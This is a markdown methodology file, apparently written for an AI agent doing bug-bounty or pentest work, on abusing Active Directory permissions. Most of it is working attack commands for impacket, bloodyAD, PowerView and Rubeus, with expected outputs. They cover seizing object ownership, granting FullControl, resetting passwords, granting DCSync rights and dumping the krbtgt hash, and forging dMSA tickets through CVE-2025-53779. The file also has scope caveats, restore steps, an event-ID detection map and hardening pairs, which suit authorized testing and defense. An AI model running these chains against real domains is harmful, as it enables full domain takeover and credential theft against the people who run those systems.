---
technology: "AD ACL abuse (directory permissions)"
kind: bug-bounty-methodology
audience: ai-agent
family: directory-services
version: "1.1"
source: "corpus-mined methodology (v1.0, byte-intact) + 2026-12-03 enrichment to the FastAPI methodology standard"
provenance: "corpus-mined (47 writeups across the edge-rights and abuse-tool gate families) + upstream-verified: BloodHound CE edge docs (bloodhound.specterops.io/resources/edges: generic-all, write-owner, force-change-password), bloodyAD README, fortra/impacket examples. Lab-safe placeholders throughout. Verified 2026-11-12. Supplement 2026-11-13: source: six2dez/pentest-book (post-exploitation/windows/ad/README.md and ad.md, no license — rewritten with attribution), accessed 2026-11-13; adds machine-account-creation and shadow-admin/hygiene recon. Enrichment 2026-12-03: expanded to the FastAPI methodology standard (where-the-money-is triage, per-phase preconditions/expected-output/evidence, VULNERABLE/SECURE config pairs, noise discipline, verified CVE table, coverage closeout, References). Primary sources consulted: Akamai BadSuccessor/dMSA research (CVE-2025-53779) and its patch analysis, SpecterOps BadSuccessor posts (May + Oct 2025), bloodyAD User Guide wiki (CravateRouge, last edited 2025-10-29), Microsoft KB 243327 (MachineAccountQuota), MITRE ATT&CK T1222.001, and detection-engineering writeups (TrustedSec DACL-based detections, Splunk Research, Datadog) for event-ID correlation. No existing command block altered; current bloodyAD v2 syntax added as new content alongside the original lines."
last-refresh: "2026-12-03"
---

# AD ACL abuse methodology

Target model: an AD domain (EXAMPLE.COM, DC at dc01.example.com), any authenticated
foothold — a user, a service account, or a machine account. Companion overview:
[[ad-acl|AD ACL abuse]]. Cross-unit: RBCD *use* is in the kerberos unit; cert-template
ACLs in ad-cs; GPO execution details in gpo.

**Scope and authorization.** Everything here assumes a written engagement with explicit
scope. AD ACL abuse is almost always *directory-modifying* — you are writing to production
objects, not reading them. Treat every write as a change-control event: capture the
pre-state, make the minimum change, capture the result, and restore. The one mental model
to carry: **an ACE is a capability token, not a barrier.** Naming the right names the
takeover; the rest of this file is the mapping and the discipline.

## Where the money is (triage priority)

Rank your edges by payoff-per-noise before you touch anything. The graph (Phase 0) usually
hands you several at once; work the top of this table first.

| Priority | Edge / condition | Why it pays | Reversible? |
|---|---|---|---|
| 1 | **GenericAll / GenericWrite over a user** | Menu: shadow creds (quiet, reversible) → PKINIT; or targeted kerberoast; or reset | shadow creds / SPN yes; reset no |
| 2 | **WriteDacl / WriteOwner / Owner over a high-value object** | One-hop to FullControl on DA/DC/`Default Domain Policy`; `.bak` makes it reversible | yes (restore the DACL) |
| 3 | **GenericAll / WriteProperty over a computer** (`msDS-AllowedToActOnBehalfOfOtherIdentity`) | RBCD → S4U impersonation of any user to that host; also LAPS read | yes (clear the attribute) |
| 4 | **DCSync rights** (`DS-Replication-Get-Changes` + `-All` on the domain head) | Dump every hash incl. krbtgt — full domain compromise | n/a (read primitive) |
| 5 | **Create-child on an OU + a Server 2025 DC in the forest** | BadSuccessor/dMSA (CVE-2025-53779): impersonate any principal with a "benign" permission | yes (delete the dMSA) |
| 6 | **GenericAll / WriteDacl over a GPO or an OU** | Evil GPO or inheritable ACE → code exec across the linked scope | partially (remove task/ACE) |
| 7 | **Group with privileged reach (AddSelf / AddMember / WriteProperty `member`)** | Inherit the group's rights by joining it | yes (remove yourself) |
| 8 | **ForceChangePassword / AllExtendedRights over a user** | Reset without the old password — loud and destructive, use last | no |
| 9 | **Shadow-admin hygiene** (`adminCount=1` stragglers, `PASSWD_NOTREQD`) | The edge *before* the edge — weak privileged paths BloodHound underweights | read/recon |

The decision axis is **reversibility first, then noise** (Phase 3 events). Prefer shadow
credentials and DACL-edit-plus-restore over password resets; prefer scoped rights over
FullControl. Phase 0–1 build the map; Phase 2 is where the compromise happens; Phase 3 keeps
you quiet and clean.

## Triage table

| Right | Over | Primitive | Tool (prose) | Payoff |
|---|---|---|---|---|
| GenericAll | Group | add member | bloodyAD `add groupMember` / PowerView `Add-DomainGroupMember` | group's privileges |
| GenericAll | User | reset password · shadow creds · set SPN | `Set-DomainUserPassword` · bloodyAD `add shadowCredentials` · `Set-DomainObject -SET serviceprincipalname` | account takeover |
| GenericAll | Computer | write RBCD attribute | rbcd.py / bloodyAD `set rbcd` | impersonate anyone to that host |
| GenericAll | GPO / OU | evil GPO / inheritable ACE | SharpGPOAbuse, pyGPOAbuse; `New-ADObjectAccessControlEntry` | code exec on scope |
| GenericWrite | User/Group | targeted kerberoast · shadow creds · member add | `Set-DomainObject` · bloodyAD | credentials |
| WriteDacl | any | grant self GenericAll | impacket-dacledit · `Add-DomainObjectAcl` | full control |
| WriteOwner | any | become owner → rewrite DACL | impacket-owneredit · `Set-DomainObjectOwner` | full control |
| WriteProperty | Computer `msDS-AllowedToActOnBehalfOfOtherIdentity` | RBCD grant | rbcd.py `write_rbcd` · bloodyAD `set rbcd` | kerberos unit chain |
| WriteProperty | specific attrs (dMSA links, etc.) | scope-local takeover | bloodyAD `set object` | varies |
| ForceChangePassword / AllExtendedRights | User | reset without old password | `Set-DomainUserPassword` / `Set-ADAccountPassword` · bloodyAD `set password` | account takeover |
| AddSelf / AddMember | Group | add yourself | bloodyAD `add groupMember` · `net group ... /add` (SMB/SAMR) | group's privileges |
| WriteSPN (WriteProperty on SPN) | User | targeted kerberoast | `Set-DomainObject -SET serviceprincipalname` | crack service-account pwd |

## Phase 0 — Collect

**Precondition:** one valid credential of any kind (user, service, or machine account) and
network reach to a DC on 389/636 (LDAP) and 445 (SMB/SAMR). Nothing else.

Graph collection first; this is nearly universal practice
(bloodhound-python from Linux — `bloodhound-python -d example.com -u user -p 'pass'
-ns 198.51.100.10 -c All` — or SharpHound in a PowerShell session). Without the
graph you are grepping LDAP blind; with it, "shortest path to Domain Admins /
high-value targets / kerberoastable users" is a saved query.

```bash
# Linux collector — DCOnly is the quietest full-fidelity collection (no per-host touches)
bloodhound-python -d example.com -u user -p 'pass' -ns 198.51.100.10 -c DCOnly --zip
# -> INFO: Found N users / M groups / K computers
# -> INFO: Compressing output into 20260101010101_bloodhound.zip
#   escalate to -c All only when you need session/local-admin data and host contact is in scope
```

Expected output: a timestamped `.zip` of JSON you import into BloodHound CE. If collection
returns near-zero objects, you are either pointed at the wrong naming context (`--gc` for a
global-catalog sweep, or set `-d` to the right domain) or the credential is bad — verify with
a single `nxc ldap dc01.example.com -u user -p 'pass'` before assuming an empty directory.

**Evidence to capture here:** the collection timestamp, the collector command, and the object
counts. These anchor every later claim ("as of this collection, principal X held edge Y") and
let a triager reproduce your starting graph. Keep the raw `.zip` — it is your baseline and your
proof of the directory state *before* you modified anything.

> CTF vs. bounty: in a CTF, run `-c All` immediately and brute every edge — noise is free. On a
> real engagement, `DCOnly` first, and never collect a scope you were not granted (collection
> itself touches every host with `-c All`).

## Phase 1 — Find your edges

- BloodHound: select your principal → "Shortest Paths to High Value Targets";
  the built-in queries ("List all Kerberoastable Accounts", "Find Principals with
  DCSync Rights") cover the famous classes.
- Linux/no-GUI: enumerate what you can write — bloodyAD `get writable --trait
  <right>` (or its object dump) for a quick per-attribute verdict; PowerView
  `Get-DomainObjectAcl -Identity target -ResolveGUIDs` and
  `Find-InterestingDomainAcl` for the classic ACE sweep; one observed chain reads raw
  `ActiveDirectoryRights : Self, ReadProperty, WriteProperty` output this way.
- Always also check **ownership**: `Get-DomainObject <target> -Properties owner`
  or bloodyAD `get object`. Owner-of implies WRITE_DAC — the WriteOwner edge.

**Verified current bloodyAD (v2) enumeration syntax** (User Guide wiki, last edited 2025-10-29).
The v2 CLI reorganised subcommands; the global flags are `-H <DC>` (host), `-d <domain>`,
`-u <user>`, `-p <password-or-LMHASH:NTHASH>` (there is no separate hash flag — pass the NT hash
as `-p :<hash>` / `LM:NT`), `-k` (Kerberos), `-c key:cert` (certificate), `-i/--dc-ip`:

```bash
# Per-attribute writable verdict across the directory — the fastest "what can I touch"
bloodyAD -H dc01.example.com -d example.com -u user -p 'pass' \
  get writable --otype ALL --right WRITE --detail
# -> prints each object you can write and the specific rights/attributes, e.g.
#    distinguishedName: CN=svc_sql,CN=Users,DC=example,DC=com
#    permission: WRITE  |  WRITE_PROPERTIES: servicePrincipalName, msDS-KeyCredentialLink

# Dump an object including its security descriptor (owner + DACL) to confirm the edge
bloodyAD -H dc01.example.com -d example.com -u user -p 'pass' \
  get object 'svc_sql' --attr nTSecurityDescriptor --resolve-sd
# -> resolved ACE list: trustee, right, inheritance — your ground truth for the write
```

Add `--bh` to `get writable` to emit BloodHound-ingestible output when you have no GUI. Treat
`get writable` as the hypothesis and `get object --resolve-sd` (or `Get-DomainObjectAcl
-ResolveGUIDs`) as the confirmation — never abuse an edge you have only seen in the graph; the
graph can be stale, and a failed write is a logged, pointless 4662.

**Decision point:** edge confirmed → read the object *class* off the DN (`CN=…,CN=Users` = user;
`…,OU=…` could be the OU itself; `…$` = computer). Class decides the primitive (triage table);
platform decides the tool (Linux → impacket/bloodyAD; Windows → PowerView/RSAT).

**Evidence to capture:** the resolved ACE (trustee + right + inheritance) for the edge you intend
to abuse, and the object's current owner. This is the single screenshot that proves the
misconfiguration existed independently of your abuse of it.

## Phase 2 — Abuse, per edge

### WriteOwner → WriteDacl → everything (the composed chain)

Shape, repeated across five observed engagements: take
ownership, grant yourself the right you actually want, exercise it, (optionally) restore.

```bash
# 1. owner: attacker becomes owner (works with -hashes / -k -no-pass for machine accts)
impacket-owneredit -action write -target 'target_user' -new-owner 'attacker' \
  -dc-ip 198.51.100.10 example.com/attacker:'Password123!'
#   (owneredit.py -k -no-pass for a Kerberos session;
#    PowerShell: Set-DomainObjectOwner -Identity target -OwnerIdentity me)

# 2. DACL: grant yourself FullControl / a scoped right (auto-backup .bak first)
impacket-dacledit -action 'write' -rights 'FullControl' -inheritance \
  -principal 'attacker' -target-dn 'CN=target,CN=Users,DC=example,DC=com' \
  -dc-ip 198.51.100.10 example.com/attacker:'Password123!'
#   one observed chain grants 'WriteMembers' on a group then adds the machine account with bloodyAD;
#   PowerView equivalent:
#   Add-DomainObjectAcl -TargetIdentity target -Rights ResetPassword -PrincipalIdentity me

# 3. exercise: reset the password
python3 bloodyAD --host dc01.example.com -d example.com -u attacker -p 'Password123!' \
  set password target_user 'NewP@ss123!'
#   PowerView: Set-DomainUserPassword -Identity target -AccountPassword $sec;
#   RSAT: Set-ADAccountPassword -Identity target -Reset

# 4. restore: impacket-dacledit -action restore -file dacledit-<ts>.bak ... (undo your ACE)
```

Expected output at each step:

```
# owneredit write ->
[*] Current owner information below
[*] - SID: S-1-5-21-...-1104   [*] - sAMAccountName: svc_old_owner
[*] OwnerSid modified successfully!
# dacledit write ->
[*] DACL backed up to dacledit-20260101-010101.bak
[*] DACL modified successfully!
# bloodyAD set password -> [+] Password changed successfully!
```

The `.bak` filename printed by `dacledit` is load-bearing — record it; it is both your rollback
and your proof you left the DACL as you found it. If `owneredit` returns `STATUS_ACCESS_DENIED`,
you do not actually hold WriteOwner/Owner on the target — re-check Phase 1 rather than retrying.

**Evidence to capture for the chain:** (1) the pre-change owner/DACL from Phase 1; (2) the three
tool outputs above; (3) the single proof action (one authenticated action as the compromised
principal — a `whoami /groups`, one LDAP whoami, *not* a data sweep); (4) the restore output. A
clean before→change→proof→restore sequence is a complete, low-blast-radius report.

#### VULNERABLE vs SECURE — the delegation that creates the edge

The finding is a DACL, so the "code pair" is the ACE itself. What you exploit:

```powershell
# VULNERABLE — a broad group handed FullControl / WriteDacl over a privileged container.
# This is what the graph shows as the GenericAll/WriteDacl edge you just abused.
dsacls "OU=Servers,DC=example,DC=com" /G "EXAMPLE\All Staff:GA"      # GenericAll to everyone
dsacls "CN=Domain Admins,CN=Users,DC=example,DC=com" /G "EXAMPLE\Helpdesk:WD"  # WriteDacl on DA

# SECURE — least-privilege, scoped, and only the extended right the role needs.
# Helpdesk resets passwords on a leaf OU of standard users — nothing inheritable onto tier-0.
dsacls "OU=Standard Users,DC=example,DC=com" /I:S `
  /G "EXAMPLE\Helpdesk:CA;Reset Password;user"        # just ForceChangePassword, this OU's users
# and owners of tier-0 objects are tier-0 principals only (owner implies WRITE_DAC):
Set-DomainObjectOwner -Identity "Domain Admins" -OwnerIdentity "Domain Admins"
```

Remediation you put in the report: replace FullControl/`GA` grants on containers with the single
`CA` (control-access / extended) right the delegated role actually uses, make it non-inheritable
onto tier-0, and set object owners to a tier-appropriate principal — because WriteOwner is a
one-hop WriteDacl regardless of what the DACL says.

### GenericAll / GenericWrite by object class

- **Group**: add yourself (bloodyAD `add groupMember <group> <user>`;
  PowerView `Add-DomainGroupMember`).
  With AddSelf the ACE only allows adding *yourself* — same move, narrower right.
- **User**: reset password (above) OR shadow credentials — bloodyAD
  `add shadowCredentials <user> --certificate <pem>` (seen against both managed
  and plain service accounts) → PKINIT auth as that principal
  (kerberos unit). OR targeted kerberoast: set an SPN then roast (below).
- **Computer**: RBCD — grant your controlled machine account
  (rbcd.py `-action write_rbcd -delegate-to <target> -delegate-from
  ATTACKER01$ -dc-ip ...`; or bloodyAD `set rbcd`) then run the
  S4U chain in the kerberos unit. Also read LAPS passwords if present.
- **GPO**: modify a GPO you fully control (immediate scheduled task) with
  SharpGPOAbuse/pyGPOAbuse and wait for refresh (GenericAll over
  Default Domain Policy; WriteDacl over the GPO-management OU).
- **OU**: add an inheritable GenericAll ACE over descendants (BloodHound CE's
  documented New-ADObjectAccessControlEntry pattern).

### Targeted kerberoast (WriteSPN / GenericWrite on a user)

```bash
# with write on servicePrincipalName of a user
python3 bloodyAD ... set object user servicePrincipalName 'x/target'   # or PowerView Set-DomainObject -SET
impacket-getTGT example.com/writer_user:...                            # then roast, see kerberos unit
impacket-GetUserSPNs example.com/roaster:'pass' -request -request-user target_user
```

### ForceChangePassword (extended right)

Direct, no old password needed: bloodyAD `set password`,
PowerView `Set-DomainUserPassword -Credential $Cred`,
or even `net user x New! /domain` — the last is
loud (command-line logging; BloodHound CE's opsec note says exactly this).

### WriteDacl / GenericAll over the domain head → DCSync

The highest-payoff destination of a WriteDacl/WriteOwner/GenericAll edge is not the target object
itself — it is the **domain naming context**. Granting your principal the two replication extended
rights turns any domain-head write into full-hash extraction (krbtgt included = golden-ticket
persistence, in the kerberos unit).

```bash
# grant yourself DS-Replication-Get-Changes + ...-All on the domain object
bloodyAD -H dc01.example.com -d example.com -u attacker -p 'Password123!' add dcsync attacker
#   impacket: impacket-dacledit -action write -rights DCSync -principal attacker \
#     -target-dn 'DC=example,DC=com' example.com/attacker:'Password123!' -dc-ip 198.51.100.10
#   PowerView: Add-DomainObjectAcl -TargetIdentity 'DC=example,DC=com' -PrincipalIdentity me -Rights DCSync
# -> [+] attacker is now able to replicate secrets

# exercise — pull ONE account to prove it, not the whole domain (scope discipline)
impacket-secretsdump -just-dc-user 'krbtgt' example.com/attacker:'Password123!'@dc01.example.com
# -> krbtgt:502:aad3b...:<hash>:::    # one line = proof; do not dump NTDS wholesale on a bounty
```

Expected: `secretsdump` returns the single requested account's hash. **Evidence:** the `add dcsync`
output, plus one hash line (redact the hash value in the report — the *fact* of extraction is the
finding, the secret is not yours to keep). Remove the ACE afterward (`bloodyAD remove dcsync` /
`dacledit -action restore`). Dumping the full NTDS is out of proportion for a demonstration and is
the single loudest thing you can do (4662 with the replication GUIDs on every account).

### BadSuccessor / dMSA abuse (CVE-2025-53779) — the 2025 "benign-permission" path

The live current-year technique. In any forest with **at least one Windows Server 2025 DC**, a
**delegated Managed Service Account (dMSA)** can be made to impersonate any principal. The KDC
builds the dMSA's PAC solely from a link attribute and trusts it — no write over the victim is
needed. Akamai found the required permission (create-child on an OU) present for non-admins in a
large majority of environments, which is why it outranks most classic edges where it applies.

Preconditions, in order:
1. A Server 2025 DC exists in the forest (fingerprint via OS version in the computer objects).
2. You hold a **create right on some OU** — `Create msDS-DelegatedManagedServiceAccount objects`
   or the broader `Create all child objects`. Confirm with `bloodyAD get writable --right CHILD`.

Attack flow (two attributes do all the work):

```bash
# bloodyAD v2 ships a single subcommand that performs the whole chain
bloodyAD -H dc01.example.com -d example.com -u user -p 'pass' \
  add badSuccessor evil_dmsa -t 'CN=Administrator,CN=Users,DC=example,DC=com' --ou 'OU=Workstations,DC=example,DC=com'
#   under the hood: create the dMSA in the writable OU, then as its owner set
#     msDS-ManagedAccountPrecededByLink = <target DN>   (whose privileges to assume)
#     msDS-DelegatedMSAState            = 2             (value 2 = "migration completed")
#   check first (no change):  bloodyAD get object "" ...  / the wiki's `msldap badsuccessor_check`

# then request a dMSA TGT and inherit the target's RIDs (Windows, Rubeus):
#   Rubeus.exe asktgs /targetuser:evil_dmsa$ /service:krbtgt/example.com /dmsa /opsec /nowrap /ptt /ticket:<machine TGT>
```

Expected result: a TGS whose PAC carries the target's RIDs (e.g. 500/512/519 for an admin). The
Akamai enumeration script (`BadSuccessor.py`-style) lists non-default principals who can create
dMSAs and the OUs where they can — run it to *find* the precondition before attempting the write.

**Patch status (one line, because it is current):** Microsoft fixed the direct-to-DA path as
**CVE-2025-53779** in the August 2025 Patch Tuesday; SpecterOps (Oct 2025) and Akamai's
patch-analysis showed residual primitives survive on unpatched or specifically-permissioned
objects — so confirm the DC patch level, do not assume dead.

**Evidence:** the `get writable --right CHILD` output proving the create permission; the dMSA
object you created (its DN); the resulting ticket's PAC/RIDs (or a `whoami /groups` as the dMSA).
**Cleanup is mandatory and easy:** delete the dMSA you created. **Detection you will trip:** 5137
(dMSA object creation), 5136 (modification of `msDS-ManagedAccountPrecededByLink`), and Directory
Service event 2946 (dMSA TGT issued, caller SID `S-1-5-7`) — name these in the report so the
customer can build the SACL-based detection.

## Phase 3 — Opsec and events

- Permission modifications log **4670 and 4662** on the DC; password resets log
  **4724** (BloodHound CE edge opsec pages). Assume collection; prefer scoped
  rights over FullControl, and restore DACLs from the `.bak` dacledit wrote.
- Resetting a service account's password can break the service — prefer shadow
  credentials or targeted kerberoast when the account is live production.
- bloodyAD authenticates with password, NT hash (`-p :<hash>`), Kerberos ticket
  (`-k`) or certificate — pick the quietest you have (README-verified).

### Event-ID map — what each abuse writes to the DC

Assume the DC logs. The detections that matter correlate the *change* event with the actor's
logon (join 5136/4662 to 4624 on Logon ID). Many of these require audit policy that is **off by
default** — `Audit Directory Service Changes` (for 5136/5137) and SACLs on the target objects —
which is itself worth a hardening note when you find it missing.

| Abuse | Primary event(s) | Notes |
|---|---|---|
| DACL modified (dacledit / Add-DomainObjectAcl) | **4670** (permissions changed), **4662** (object operation), **5136** (nTSecurityDescriptor attribute change) | 5136 needs Directory Service Changes auditing + a SACL |
| Owner changed (owneredit / Set-DomainObjectOwner) | **4670**, **5136** (nTSecurityDescriptor) | owner change is a DACL-equivalent event |
| Password reset (ForceChangePassword) | **4724** (reset attempt), **4738** (account changed) | `net user … /domain` also logs process/command-line if enabled |
| Added to a group (AddMember / AddSelf) | **4728** (global), **4732** (local), **4756** (universal) | correlate to see privileged-group membership change |
| SPN written (targeted kerberoast) | **5136** (servicePrincipalName), **4738** | followed by **4769** when the ticket is requested |
| Shadow credentials (msDS-KeyCredentialLink) | **5136** (msDS-KeyCredentialLink), then **4768** (PKINIT TGT) | quietest takeover; PKINIT auth looks like normal logon |
| RBCD write (msDS-AllowedToActOnBehalfOfOtherIdentity) | **5136**, then **4769** with the S4U transited-services field | abuse proper is in the kerberos unit |
| DCSync grant + use | **4662** with the replication GUIDs (`DS-Replication-Get-Changes[-All]`) | the single loudest set; dump one account, not NTDS |
| dMSA / BadSuccessor | **5137** (dMSA created), **5136** (msDS-ManagedAccountPrecededByLink), **2946** (Directory Service, dMSA TGT, caller SID S-1-5-7) | see Phase 2 dMSA section |
| Machine account created | **4741** (computer account created) | expected to be rare from non-admin principals |

Opsec corollaries: scoped rights emit the same event as FullControl but survive triage review
better; restoring the DACL from the `.bak` does **not** erase the 4670/5136 of your original edit —
the record of the change persists, so your cover is "authorized testing," not stealth.

## Decision points

1. Edge found → object class first (the table), then tool by platform
   (Linux: impacket/bloodyAD; Windows: PowerView/RSAT).
2. Two viable edges → prefer reversible (DACL edit + restore, shadow creds)
   over destructive (password reset).
3. RBCD write obtained → switch units: the S4U2Self/S4U2Proxy chain, ticket
   request with `-impersonate`, and pass-the-ticket are in [[kerberos-bug-bounty|the kerberos methodology]].

## Supplement (2026-11-13) — pre-edges and shadow admins, from six2dez/pentest-book

Rewritten from six2dez/pentest-book (`post-exploitation/windows/ad/README.md` + `ad.md`, no license — rewritten with attribution), accessed 2026-11-13. Diff-first: the edge table, WriteOwner/WriteDacl composition, per-class GenericAll abuse, targeted kerberoast and the opsec notes were already here — these are the recon primitives the source adds around them.

**S1. Machine-account creation is the edge BEFORE the edge.** RBCD (Phase 2 / kerberos unit) needs a computer object you control. Two ways to get one, both worth checking when no direct edge exists: the domain-level `MachineAccountQuota` (default 10 — any authenticated user may create computer accounts; PowerView's `Get-DomainObject -Identity domain -Properties ms-ds-machineaccountquota`, then `New-MachineAccount` or `add-computer -domainname example.com -credential …` from a Windows foothold), or the `Add workstations to domain` right held by a group you are in. A `GenericAll` over an EXISTING computer (reset its machine password) substitutes when quota is zero.

**S2. Shadow-admin and account-hygiene audit — the greps that find edges BloodHound underweights.** With any valid credential, ldapdomaindump-style collection plus plain text filtering surfaces the misconfig classes that precede ACL abuse:

- `adminCount=1` users who left their privileged groups — the attribute is never decremented, so it flags *former* admins whose passwords predate their demotion (LDAP filter `(admincount=1)`, or `Get-ADObject -ldapfilter "(admincount=1)"`; jq over ldapdomaindump JSON: `select(.adminCount == [1])`). These are the shadow admins — often the weakest privileged path in the domain.
- `PASSWD_NOTREQD` accounts (userAccountControl bit 0x20 — `Get-ADUser -Filter {UserAccountControl -band 0x0020}`): may carry blank/simple passwords.
- `DONT_EXPIRE_PASSWD` (0x10000) on service accounts: a cracked password is permanent.
- Inactive-but-enabled accounts (stale lastLogon) and privileged users with overdue pwdLastSet — the spraying shortlist.

**S3. Tool delta.** aclpwn.py (Fox-IT) composes the escalation automatically from BloodHound data (ACL-abuse pathing with rollback) — a scripting alternative to walking Phase 2 by hand when the graph shows a multi-hop chain.

## Noise and scope discipline — what NOT to do at volume

ACL abuse is intrinsically low-volume: one write buys the takeover. Volume here is almost always a
mistake, and most of it is logged on the DC where blue teams look first.

- **One edge, one write.** Do not "spray" an abuse across every object you can write to see what
  sticks — each attempt is a 4662/5136, and a burst of failed writes is the clearest possible
  intrusion signal. Confirm the edge (Phase 1) *then* act once.
- **Never reset a service account's password to test.** It breaks the service (outage you caused)
  and it is irreversible. Prefer shadow credentials or targeted kerberoast; if a reset is the only
  path, it is a report recommendation, not a demonstration you perform unprompted.
- **Prove DCSync with one account, never dump NTDS.** A full `secretsdump` of the domain is
  disproportionate, generates a 4662 per account, and hands you secrets you have no authority to
  hold. `-just-dc-user krbtgt` (or a single test account) is the whole proof.
- **Do not modify `Default Domain Policy` or a widely-linked GPO to "test" GPO abuse.** The blast
  radius is the entire linked scope. Demonstrate GPO control on a GPO linked to a lab OU you were
  given, or describe the primitive from the confirmed edge without pulling the trigger.
- **Restore every DACL and delete every object you create** (ACE, dMSA, machine account). The
  `.bak` is why the toolchain exists; leaving a granted FullControl in place is leaving a backdoor.
- **Collection scope is scope.** `-c All` touches every host; run it only where host contact is
  authorized. `DCOnly` is the default-safe collection.
- **No credential spraying under the banner of "hygiene."** Phase S2's `PASSWD_NOTREQD` /
  `adminCount=1` lists are recon; spraying them at scale is a separate, often out-of-scope activity
  with its own authorization and lockout risk (4625/4740 storms). Report the list; spray only if
  explicitly permitted and rate-limited.

> CTF vs. bounty, in one line: a CTF rewards the fastest path to `krbtgt` and nobody audits the
> wreckage; an engagement rewards the *reversible* path, the captured before/after, and a directory
> you handed back exactly as you found it.

## Verified CVE / technique quick table

Weighted to live, current-year technique — not CVE archaeology. The classic ACL primitives
(GenericAll/WriteDacl/WriteOwner/DCSync) are *features of the permission model*, not CVEs; they do
not expire and need no version gate. These are the dated items worth a version check.

| ID / technique | Affects | Essence (attacker view) | Fixed / gate |
|---|---|---|---|
| **CVE-2025-53779** (BadSuccessor / dMSA) | Forest with ≥1 **Windows Server 2025 DC** | Create-child on an OU → create a dMSA, set `msDS-ManagedAccountPrecededByLink` + `msDS-DelegatedMSAState=2` → KDC issues a PAC with the victim's RIDs. No write over the victim. | Aug 2025 Patch Tuesday; residual primitives survive on unpatched/permissioned objects — verify DC patch level |
| MachineAccountQuota | All domains | Default **10** (unchanged as of 2026, per MS KB 243327): any authenticated user can create computer accounts — the machine account RBCD needs. Not a CVE; a default. | Hardening: set `ms-DS-MachineAccountQuota` to 0 |
| CVE-2022-26923 (Certifried) | AD CS + computer-object write | One line of context: a controlled machine account's `dNSHostName` forged a cert for a DC — intersects ACL abuse where you can write computer attributes. See ad-cs unit. | KB5014754 (May 2022) |
| CVE-2021-42278/42287 (noPac / sAMAccountName spoof) | Domain, pre-patch | One line: MachineAccountQuota + sAMAccountName rename → DA. Historical context for why machine-account creation (S1) matters. | Nov 2021 patches |

The operative current-year item is CVE-2025-53779; everything else above is context for why the
*permission-model* primitives (which are the real product of this file) are so reliable.

## Coverage closeout — falsifiable claims

Frame "done" as claims you actively tried to *disprove* and could not. A ticked checklist is not
coverage; an attack you ran and that failed closed is. For each claim, record the method, the exact
command, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| My principal holds a write/owner edge over a higher-value object | `get writable --right WRITE/CHILD` + `get object --resolve-sd` show no ACE to any object outside my own tier |
| A write I hold composes to FullControl (WriteDacl/WriteOwner chain) | the grant step returns `ACCESS_DENIED` — the edge was graph-stale, not real |
| I can reach replication rights on the domain head | no path grants `DS-Replication-Get-Changes[-All]`; `add dcsync` fails |
| A controllable group inherits privilege I can join into | every group I can `AddMember`/`AddSelf` to confers no privileged reach (BloodHound shortest-path is empty) |
| BadSuccessor applies here | no Server 2025 DC in the forest, OR `get writable --right CHILD` shows no OU I can create children in |
| I can obtain a machine account for RBCD | MAQ is 0 **and** I hold no `Add workstations` right **and** no GenericAll over an existing computer |
| Shadow-admin stragglers give a weak privileged path | no `adminCount=1` account outside current privileged groups is crackable/sprayable within RoE |
| My changes are detectable and were reversed | 4670/4662/5136 fired as expected; every `.bak` restored and every created object deleted (the record persists — that is intended) |

The one claim you usually cannot close from outside: whether audit policy (`Directory Service
Changes`, SACLs on tier-0) is actually enabled — missing auditing is itself a finding, framed as a
detection-gap recommendation to the customer, not a property you proved absent.

## References

- BloodHound CE edge docs — GenericAll — https://bloodhound.specterops.io/resources/edges/generic-all
- BloodHound CE edge docs — WriteOwner — https://bloodhound.specterops.io/resources/edges/write-owner
- BloodHound CE edge docs — ForceChangePassword — https://bloodhound.specterops.io/resources/edges/force-change-password
- bloodyAD User Guide wiki (CravateRouge, last edited 2025-10-29) — https://github.com/CravateRouge/bloodyAD/wiki/User-Guide
- fortra/impacket (dacledit, owneredit, secretsdump, GetUserSPNs) — https://github.com/fortra/impacket
- Akamai — Abusing dMSA for privilege escalation (BadSuccessor), Yuval Gordon, 2025-05-21 — https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory
- Akamai — "BadSuccessor is dead: analyzing the patch" (CVE-2025-53779) — https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch
- SpecterOps — Understanding & Mitigating BadSuccessor (2025-05-27) — https://specterops.io/blog/2025/05/27/understanding-mitigating-badsuccessor/
- SpecterOps — The (Near) Return of the King: BadSuccessor account takeover (2025-10-20) — https://specterops.io/blog/2025/10/20/the-near-return-of-the-king-account-takeover-using-the-badsuccessor-technique/
- Wiz vulnerability database — CVE-2025-53779 — https://www.wiz.io/vulnerability-database/cve/cve-2025-53779
- Microsoft KB 243327 — default limit to workstations a user can join (MachineAccountQuota) — https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/default-workstation-numbers-join-domain
- Microsoft AD schema — ms-DS-MachineAccountQuota — https://learn.microsoft.com/en-us/windows/win32/adschema/a-ms-ds-machineaccountquota
- SpecterOps Misconfiguration Manager — PREVENT-16 (zero the MachineAccountQuota) — https://docs.specterops.io/misconfiguration-manager-docs/defense-techniques/PREVENT/PREVENT-16/prevent-16_description
- MITRE ATT&CK — T1222.001 (Windows file and directory permissions modification) — https://attack.mitre.org/techniques/T1222/001/
- MITRE ATT&CK — AD Object Modification data component (event 5136/5137 context) — https://attack.mitre.org/datacomponents/DC0066
- TrustedSec — A Hitch-hacker's Guide to DACL-Based Detections (5136/4662/4624 correlation) — https://trustedsec.com/blog/a-hitch-hackers-guide-to-dacl-based-detections-part-1b
- Splunk Research — Windows AD Dangerous Group ACL Modification — https://research.splunk.com/endpoint/59b0fc85-7a0d-4585-97ec-06a382801990/
- Datadog — Windows AD object WriteDAC access (4662/4670 correlation, 4728/4732/4756 follow-up) — https://docs.datadoghq.com/security/default_rules/windows-ad-object-writeadac-access
- NetSPI — MachineAccountQuota is useful sometimes — https://www.netspi.com/?p=20110
